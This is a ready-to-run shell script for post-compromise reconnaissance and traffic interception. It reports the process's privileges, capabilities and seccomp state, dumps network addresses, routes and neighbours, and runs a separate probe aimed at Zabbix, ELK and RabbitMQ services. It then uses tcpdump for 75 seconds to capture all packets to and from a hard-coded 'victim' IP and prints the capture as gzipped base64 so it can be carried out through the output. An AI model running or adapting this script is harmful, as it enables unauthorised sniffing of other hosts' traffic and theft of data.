#!/bin/sh
set +e

export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
VICTIM_IP="${VICTIM_IP:-147.45.240.136}"

echo "=== L2_SERVICE_PROBE_START ==="
date -u
hostname
id
grep -E '^(CapInh|CapPrm|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status 2>/dev/null
echo "--- ADDR ---"
ip -o addr 2>/dev/null
echo "--- ROUTE ---"
ip route 2>/dev/null
echo "--- NEIGH ---"
ip neigh 2>/dev/null

echo "=== ZABBIX_ELK_RABBIT_BEGIN ==="
python3 /probe.py
echo "=== ZABBIX_ELK_RABBIT_END ==="

echo "=== L2_CAPTURE_BEGIN victim=$VICTIM_IP ==="
date -u
rm -f /tmp/l2_victim.pcap /tmp/l2.err
tcpdump -i eth0 -nn -s 0 -U -w /tmp/l2_victim.pcap "host $VICTIM_IP or arp host $VICTIM_IP" 2>/tmp/l2.err &
TPID=$!
sleep 75
kill -INT "$TPID" 2>/dev/null
wait "$TPID" 2>/dev/null
sleep 1

echo "=== TCPDUMP_STDERR ==="
cat /tmp/l2.err 2>/dev/null
echo "=== L2_CAPTURE_STATS ==="
ls -l /tmp/l2_victim.pcap 2>/dev/null
CAP_PKTS="$(tcpdump -nn -r /tmp/l2_victim.pcap 2>/dev/null | wc -l)"
echo "L2_CAPTURED_PACKETS=$CAP_PKTS"
echo "=== L2_FIRST_50 ==="
tcpdump -nn -tttt -e -r /tmp/l2_victim.pcap 2>/dev/null | head -50
echo "=== L2_ARP ==="
tcpdump -nn -e -r /tmp/l2_victim.pcap arp 2>/dev/null | head -20
if [ "$CAP_PKTS" -gt 0 ]; then
    echo "=== L2_PCAP_GZIP_BASE64_BEGIN ==="
    gzip -c /tmp/l2_victim.pcap | openssl base64 | head -c 120000
    echo "=== L2_PCAP_GZIP_BASE64_END ==="
    echo
fi
echo "=== L2_CAPTURE_END ==="
